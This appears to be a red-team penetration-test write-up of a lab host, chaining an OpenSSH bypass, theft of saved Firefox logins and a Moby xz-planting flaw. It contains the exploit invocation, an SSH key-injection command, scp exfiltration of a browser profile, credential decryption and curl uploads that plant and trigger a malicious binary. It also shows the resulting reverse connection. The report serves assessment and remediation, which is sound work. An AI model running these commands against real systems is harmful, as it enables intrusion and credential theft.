---
title: "SSH Bypass to Container Root — Firefox Credentials and a Trojanized xz"
description: "A penetration test of an Alpine Linux host running OpenSSH 10.6 and a credential-gated deployment endpoint. The chain starts with a musl/PAM authentication bypass on the alpine account, recovers bob's saved Firefox login from logins.json, and ends with daemon-context code execution through a decompression-path flaw in Moby."
date: 2026-11-28
status: "research"
category: "Red Team"
stack: [OpenSSH, Alpine Linux, musl, Firefox, Moby, Docker, curl, firefox_decrypt]
tags: [pentest-report, openssh, musl, pam, cve-2026-123158, firefox, credential-access, moby, cve-2026-41567, container, privilege-escalation]
draft: false
---

**Target:** `10.129.248.123` (doubletake.htb)  
**Assessment Type:** External Network / Linux Host  
**Testing Period:** 12 November 2026  
**Overall Risk Rating:** **CRITICAL**

---

## Executive Summary

The assessment identified a complete compromise of an Alpine Linux host through a chain of two vulnerabilities and a credential-recovery step. Starting from an unauthenticated network position, the tester obtained an `alpine` shell by exploiting **CVE-2026-123158**, an OpenSSH password-authentication bypass that affects musl libc systems without PAM. The bypass converted a locked account into an interactive session.

From that session, the tester staged an ED25519 key, copied the `zentara.default` Firefox profile, and recovered `bob`'s saved login from `logins.json`. The decoded credentials authenticated to the same host over SSH and exposed `user.txt`.

The `bob` account had access to a deployment endpoint. An uncompressed `plant.tar` uploaded with `workspace=/` placed an attacker-controlled `xz` binary at `/usr/bin/xz`. A subsequent `.tar.xz` upload triggered **CVE-2026-41567**: the daemon resolved `xz` from the container filesystem and executed the planted binary with the daemon's privileges. The collected transcript confirms the inbound connection; the final host root transcript is not present in the notes.

For the full technical deep dive into the two vulnerabilities, see: **[Two Trust Decisions in the Wrong Order →](/research/openssh-musl-pam-moby-xz-trust-decisions)**.

### Business Impact

Complete compromise of the Linux host and the services it hosts. An attacker with host-level access can read files reachable from the daemon context, modify deployment artifacts, and use the deployment endpoint as a persistent code-execution primitive. The SSH bypass is reachable without credentials; the Firefox profile is readable by a low-privileged account; the deployment endpoint accepts archives from that same account.

### Immediate Actions Required

| Priority | Action | Timeline |
|---|---|---|
| **P0** | Patch OpenSSH to 10.6p2 or the Alpine backport; enable PAM or disable password authentication | 24 hours |
| **P0** | Rotate `bob`'s password and remove saved logins from the Firefox profile | 24 hours |
| **P0** | Upgrade Docker Engine to 29.5.1 or later; restrict archive uploads | 24 hours |
| **P1** | Restrict the deployment endpoint to trusted users and trusted images | 1 week |
| **P1** | Audit container images for writable `/usr/bin` and unexpected helpers | 1 week |
| **P2** | Segment the container network from the host management plane | 2 weeks |

---

## Scope and Methodology

### In-Scope

- Single host: `10.129.248.123` (Linux, Alpine)
- All TCP services exposed by the host: SSH (22), HTTP (80)
- The nginx-fronted deployment application and its archive upload endpoint
- The Docker/Moby daemon reachable through the deployment endpoint

### Out-of-Scope

- Any host other than `10.129.248.123`. Only this IP is reachable from the assessment network.
- Internal container-to-container traffic beyond what the deployment endpoint exposed.

### Methodology

The assessment followed the PTES framework:

1. **Reconnaissance** — Port scanning, service enumeration
2. **Initial Access** — OpenSSH password bypass on `alpine` (CVE-2026-123158)
3. **Foothold** — Key injection and persistent SSH access
4. **Credential Access** — Firefox profile exfiltration and `logins.json` decryption
5. **Lateral Confirmation** — `bob` SSH login and `user.txt`
6. **Privilege Escalation** — Archive upload plant and decompression-path trigger (CVE-2026-41567)

---

## Reconnaissance

Initial port scanning revealed two exposed services:

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.6 (protocol 2.0)
80/tcp open  http    nginx 1.24.0 (Ubuntu)
| http-auth:
| HTTP/1.1 401 UNAUTHORIZED
|_  Basic realm=Zentara
```

Two facts shaped the assessment. OpenSSH 10.6 on an Alpine host is a candidate for the musl/PAM bypass: Alpine uses musl libc and typically does not ship PAM by default. The web service required Basic authentication before any deployment functionality was reachable, which made `bob`'s saved login the pivot into the endpoint.

---

## Findings

### Finding 1 — OpenSSH Password Bypass on Alpine (`alpine`)

| Attribute | Value |
|---|---|
| **Severity** | Critical |
| **CVSS 4.0** | 9.3 |
| **Vector** | `CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N` |
| **CVE** | CVE-2026-123158 |
| **CWE** | CWE-287 (Improper Authentication) |
| **MITRE ATT&CK** | T1078 (Valid Accounts) |

**Description**

The `alpine` account had `*` in its password field, which should make password authentication impossible. OpenSSH on musl without PAM compared a 300-byte password against that field and accepted it.

**Evidence — Bypass**

The PoC was run against the account with a 300-byte input:

```
python3 sshole_poc.py -t 10.129.248.123 -p 22 -u alpine -l 300
```

The bypass succeeded. An ED25519 key was then injected through the same PoC to convert the bypass into persistent access:

```
ssh-keygen -t ed25519 -f ./doubletake_key -N ""
PUBKEY=$(cat ./doubletake_key.pub)
python3 sshole_poc.py ... -c "mkdir -p ~/.ssh && echo '$PUBKEY' >> ~/.ssh/authorized_keys ..."
ssh -i ./doubletake_key alpine@10.129.248.123
```

The second SSH connection used the key, not the password bypass. The distinction matters: the bypass is a password-authentication failure; the injected key is a separate authentication path that survives a password-policy change.

**Impact**

An unauthenticated attacker obtains an interactive shell as `alpine` and can stage persistent key access. This is the entry point for the credential recovery in Finding 2.

**Remediation**

- Patch OpenSSH to 10.6p2 or the Alpine backport.
- Enable PAM on systems that rely on it; otherwise disable password authentication.
- Audit accounts with `*` password fields when password authentication is enabled.
- Rotate `alpine`'s authorized keys and monitor `authorized_keys` modifications.

For the authentication decision itself, see **[Part One — The SSH Authentication Bypass →](/research/openssh-musl-pam-moby-xz-trust-decisions#part-one--the-ssh-authentication-bypass)**.


---

### Finding 2 — Firefox Profile Exposed `bob`'s Saved Login

| Attribute | Value |
|---|---|
| **Severity** | High |
| **CVSS 4.0** | 8.2 |
| **Vector** | `CVSS:4.0/AV:L/AC:L/AT:N/PR:L/UI:N/VC:H/VI:N/VA:N/SC:H/SI:N/SA:N` |
| **CWE** | CWE-312 (Cleartext Storage of Sensitive Information) |
| **MITRE ATT&CK** | T1555.003 (Credentials from Web Browsers) |

**Description**

The `alpine` home directory contained a Firefox profile at `~/.mozilla/firefox/zentara.default`. The profile was readable by the `alpine` account and held `logins.json`, `key4.db`, `cert9.db`, and `signedInUser.json`.

**Evidence — Profile exfiltration**

The profile was copied to the attacking host:

```
scp -i doubletake_key -r alpine@10.129.248.123:/home/alpine/.mozilla/firefox/zentara.default ./loot/
```

**Evidence — Login recovery**

`firefox_decrypt` was run against the copied profile:

```
Website:   http://172.17.0.1
Username:  'Ym9i'
Password:  '[REDACTED]'
```

The username field decoded to `bob`. The password field was Base64-encoded and decoded to `[REDACTED]`.

**Evidence — Lateral confirmation**

The recovered credentials authenticated over SSH:

```
ssh bob@10.129.248.123
...
7f906e0ee8ec:~$ cat user.txt
[REDACTED]
```

**Impact**

`bob` was a local account on the same Alpine host. The recovered credential was not limited to the web application: it provided SSH access and exposed `user.txt`. The same credential also granted access to the deployment endpoint used in Finding 3.

**Remediation**

- Remove saved credentials from browser profiles on shared or service accounts.
- Encrypt or restrict access to profile directories.
- Rotate `bob`'s password and review credential reuse across services.

---

### Finding 3 — Moby Decompression Path Executed an Attacker-Controlled `xz`

| Attribute | Value |
|---|---|
| **Severity** | High |
| **CVSS 4.0** | 8.7 |
| **Vector** | `CVSS:4.0/AV:N/AC:L/AT:N/PR:L/UI:N/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N` |
| **CVE** | CVE-2026-41567 |
| **CWE** | CWE-427 (Uncontrolled Search Path Element) |
| **MITRE ATT&CK** | T1610 (Deploy Container) |

**Description**

The deployment endpoint, authenticated as `bob`, accepted multipart uploads with an `archive` file and a `workspace` field. An uncompressed `plant.tar` uploaded with `workspace=/` placed an attacker-controlled `xz` binary at `/usr/bin/xz`. A subsequent `.tar.xz` upload caused the daemon to resolve `xz` from the container filesystem instead of the host, and executed the planted binary with the daemon's privileges.

**Evidence — Plant**

```
curl -u bob:[REDACTED] \
  -F 'archive=@plant.tar' \
  -F 'workspace=/' \
  http://10.129.248.123/deploy
```

The archive extracted to the filesystem root, placing the controlled `xz` at `/usr/bin/xz`.

**Evidence — Trigger**

```
curl -u bob:[REDACTED] \
  -F 'archive=@trigger.tar.xz' \
  -F 'workspace=/workspace' \
  http://10.129.248.123/deploy
```

The daemon invoked the decompressor, and the listener on the attacking host received a connection from the target:

```
connect to [10.10.15.127] from doubletake.htb [10.129.248.123] ...
```

The transcript collected in the notes stops at the inbound connection; the final `id` / `root.txt` output is not included.

**Impact**

Code execution in the daemon context. The binary ran because the daemon resolved `xz` from the container filesystem, and it ran with the daemon's privileges — not the container's. This is the difference between a container-local compromise and a host-level compromise. The precondition was `bob`'s deployment access combined with a writable container filesystem; both were present.

**Remediation**

- Upgrade Docker Engine to 29.5.1 or later.
- Resolve decompression binaries from the host, not the container.
- Avoid uploading compressed archives into containers whose filesystem is attacker-influenced.
- Restrict `workspace=/` and writes outside designated directories.

For the daemon-side mechanism, see **[Part Two — The Docker Decompression Path →](/research/openssh-musl-pam-moby-xz-trust-decisions#part-two--the-docker-decompression-path)**.

---

## Attack Chain

```
[1] Port scan → 22 (SSH), 80 (HTTP)
    │
    ▼
[2] SSH bypass (CVE-2026-123158) → alpine shell
    │
    ▼
[3] Key injection → persistent ED25519 access
    │
    ▼
[4] Firefox profile exfiltration → logins.json
    │
    ▼
[5] Base64 decode → bob:[REDACTED] → SSH login → user.txt
    │
    ▼
[6] Deployment endpoint access as bob
    │
    ▼
[7] plant.tar (workspace=/) → /usr/bin/xz
    │
    ▼
[8] trigger.tar.xz → daemon executes planted xz (CVE-2026-41567)
    │
    ▼
[9] Inbound connection from doubletake.htb
```

Each transition changed the scope: from unauthenticated network access to an account shell; from a password bypass to key-based access; from `alpine` to `bob`; from local user to daemon-adjacent code execution.

---

## Recommendations Summary

| Priority | Finding | Recommendation |
|---|---|---|
| **P0** | SSH bypass (CVE-2026-123158) | Patch to 10.6p2; enable PAM or disable password authentication |
| **P0** | Firefox saved login | Rotate `bob`; remove saved logins from profiles |
| **P0** | Moby decompression path (CVE-2026-41567) | Upgrade Docker Engine to 29.5.1+ |
| **P1** | Key injection | Rotate `alpine` authorized keys; monitor modifications |
| **P1** | Deployment endpoint | Restrict to trusted users; log archive uploads |
| **P2** | Container network | Segment from the host management plane |

---

## Appendix — Tools and References

**Tools used in this assessment:**

- `nmap` — port scanning and service detection
- `sshole_poc.py` — CVE-2026-123158 proof of concept
- `ssh-keygen` / `ssh` — key staging and authenticated access
- `scp` — Firefox profile exfiltration
- `firefox_decrypt` — `logins.json` decryption
- `base64` — credential field decoding
- `curl` — deployment endpoint interaction

**Commands referenced:**

```
nmap -sV -p22,80 10.129.248.123
python3 sshole_poc.py -t 10.129.248.123 -p 22 -u alpine -l 300
ssh-keygen -t ed25519 -f ./doubletake_key -N ""
scp -i doubletake_key -r alpine@10.129.248.123:/home/alpine/.mozilla/firefox/zentara.default ./loot/
python3 firefox_decrypt/firefox_decrypt.py ./loot/zentara.default
echo 'Ym9i' | base64 -d
curl -u bob:[REDACTED] -F 'archive=@plant.tar' -F 'workspace=/' http://10.129.248.123/deploy
curl -u bob:[REDACTED] -F 'archive=@trigger.tar.xz' -F 'workspace=/workspace' http://10.129.248.123/deploy
```

**Flag recovered:**

```
user.txt: [REDACTED]
```

**Full technical deep dive:**

[Two Trust Decisions in the Wrong Order →](/research/openssh-musl-pam-moby-xz-trust-decisions)

**References:**

- OpenSSH 10.6p2 release notes — CVE-2026-123158 workaround for musl without PAM
- Alpine Linux openssh advisory — fixed packages
- Moby / Docker Engine advisory — CVE-2026-41567, fixed in 29.5.1 and moby/moby v2.0.0-beta.14
- MITRE ATT&CK T1078 — Valid Accounts
- MITRE ATT&CK T1555.003 — Credentials from Web Browsers

---

## Takeaway

The chain combines two distinct vulnerability classes — an authentication bypass and a decompression-path code execution — connected by a credential-recovery step. The SSH bypass gives an account shell; the Firefox profile turns that shell into a credential-recovery position; `bob`'s credentials turn the deployment endpoint into a daemon interaction; and the Moby flaw turns an archive upload into code execution.

None of these steps required a novel technique. The bypass is documented in the OpenSSH release notes; the credential recovery is a standard browser-profile workflow; the Moby decompression path is a CWE-427 pattern that defenders have seen in other daemon contexts. The chain is small scope changes, not a single catastrophic bug.

The most consequential fix is the one that breaks the ordering: patch OpenSSH and Moby, rotate `bob`, and stop treating a container filesystem as a trusted source of host executables.
